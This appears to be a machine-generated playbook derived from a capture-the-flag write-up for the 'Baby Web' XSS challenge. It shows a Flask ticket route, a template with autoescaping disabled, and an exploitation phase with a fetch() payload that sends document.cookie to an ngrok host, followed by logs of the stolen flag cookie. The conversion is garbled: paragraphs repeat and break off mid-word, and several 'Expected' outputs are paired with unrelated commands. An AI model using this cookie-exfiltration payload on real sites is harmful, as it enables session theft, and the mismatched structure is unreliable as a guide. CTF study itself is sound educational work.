# Baby Web

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7EA844CA03CBDEB4`
> Repository: siunam321/CTF-Writeups
> Original path: Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Grey Cat The Flag 2023 Qualifiers
**Difficulty:** 

## Description

152 solves / 50 points Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

152 solves / 50 points Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Baby Web and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file

## Phases

### enumeration: Enumeration

Home page: In here, we can report an issue to admins, and it says "Only admins with a special cookie can see the tickets.". So, our goal is to exploit some client-side vulnerabilities like Cross-Site Scripting (XSS) to exfiltrate the admin bot's cookie??* In this challenge, we can download a file: In server.py, we can see how all the routes are being implemented. In route /, we see this: When we send a POST request to route /, it'll parse our ticket's message to a link: /ticket?message={quote(me

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:18:31(HKT)]
└> file dist.zip
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:18:31(HKT)]
└> unzip dist.zip
Archive:  dist.zip
  inflating: adminbot.py
  inflating: constants.py
  inflating: dockerfile
 extracting: requirements.txt
  inflating: server.py
  inflating: templates/base.html
  inflating: templates/index.html
  inflating: templates/ticket.html
```

**Expected:** {% extends 'base.html' %}
{% block content %}
This is your admin ticket content
{% autoescape false %} {{ message }} {% endautoescape %}
{% endblock %}

### enumeration: Enumeration (command 2)

Home page: In here, we can report an issue to admins, and it says "Only admins with a special cookie can see the tickets.". So, our goal is to exploit some client-side vulnerabilities like Cross-Site Scripting (XSS) to exfiltrate the admin bot's cookie??* In this challenge, we can download a file: In server.py, we can see how all the routes are being implemented. In route /, we see this: When we send a POST request to route /, it'll parse our ticket's message to a link: /ticket?message={quote(me

```python
BASE_URL = "http://localhost:5000/"

@app.route('/', methods=['GET', 'POST'])
def index():
    if request.method == "GET":
        return render_template('index.html')
    
    message = request.form.get('message')
    if len(message) == 0:
        flash("Please enter a message")
        return render_template('index.html')

    link = f"/ticket?message={quote(message)}"

    # Admin vists the link here
    visit(BASE_URL, f"{BASE_URL}{link}")

    return redirect(link)
```

**Expected:** {% extends 'base.html' %}
{% block content %}
This is your admin ticket content
{% autoescape false %} {{ message }} {% endautoescape %}
{% endblock %}

### enumeration: Enumeration (command 3)

Home page: In here, we can report an issue to admins, and it says "Only admins with a special cookie can see the tickets.". So, our goal is to exploit some client-side vulnerabilities like Cross-Site Scripting (XSS) to exfiltrate the admin bot's cookie??* In this challenge, we can download a file: In server.py, we can see how all the routes are being implemented. In route /, we see this: When we send a POST request to route /, it'll parse our ticket's message to a link: /ticket?message={quote(me

```python
@app.route('/ticket', methods=['GET'])
def ticket_display():
    message = request.args.get('message')
    return render_template('ticket.html', message=message)
```

**Expected:** {% extends 'base.html' %}
{% block content %}
This is your admin ticket content
{% autoescape false %} {{ message }} {% endautoescape %}
{% endblock %}

### exploitation: Exploitation

With that said, we can craft a payload that sends the admin bot's flag cookie: Setup a port forwarding service, like Ngrok: Setup a web server, like Python's http.server: Submit a new ticket with the following XSS payload: This payload will send a GET request to my Ngrok port forwarding service with GET paremeter c and the flag's cookie value using fetch() API. We got the flag! Flag: <REDACTED_FLAG>

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:50:04(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:49:25(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://d347-{Redacted}.ngrok-free.app -> http://localhost:80            
[...]

### exploitation: Exploitation (command 2)

With that said, we can craft a payload that sends the admin bot's flag cookie: Setup a port forwarding service, like Ngrok: Setup a web server, like Python's http.server: Submit a new ticket with the following XSS payload: This payload will send a GET request to my Ngrok port forwarding service with GET paremeter c and the flag's cookie value using fetch() API. We got the flag! Flag: <REDACTED_FLAG>

Documented artifact:
fetch(`https://d347-{Redacted}.ngrok-free.app/?c=${document.cookie}`);

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:49:25(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://d347-{Redacted}.ngrok-free.app -> http://localhost:80            
[...]

### exploitation: Exploitation (command 3)

With that said, we can craft a payload that sends the admin bot's flag cookie: Setup a port forwarding service, like Ngrok: Setup a web server, like Python's http.server: Submit a new ticket with the following XSS payload: This payload will send a GET request to my Ngrok port forwarding service with GET paremeter c and the flag's cookie value using fetch() API. We got the flag! Flag: <REDACTED_FLAG>

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:50:04(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
127.0.0.1 - - [19/May/2023 23:08:45] "GET /?c= HTTP/1.1" 200 -
127.0.0.1 - - [19/May/2023 23:08:45] "GET /?c=flag=<REDACTED_FLAG> HTTP/1.1" 200 -
```

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web)-[2023.05.19|22:49:25(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://d347-{Redacted}.ngrok-free.app -> http://localhost:80            
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Grey-Cat-The-Flag-2023-Qualifiers/Web/Baby-Web/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
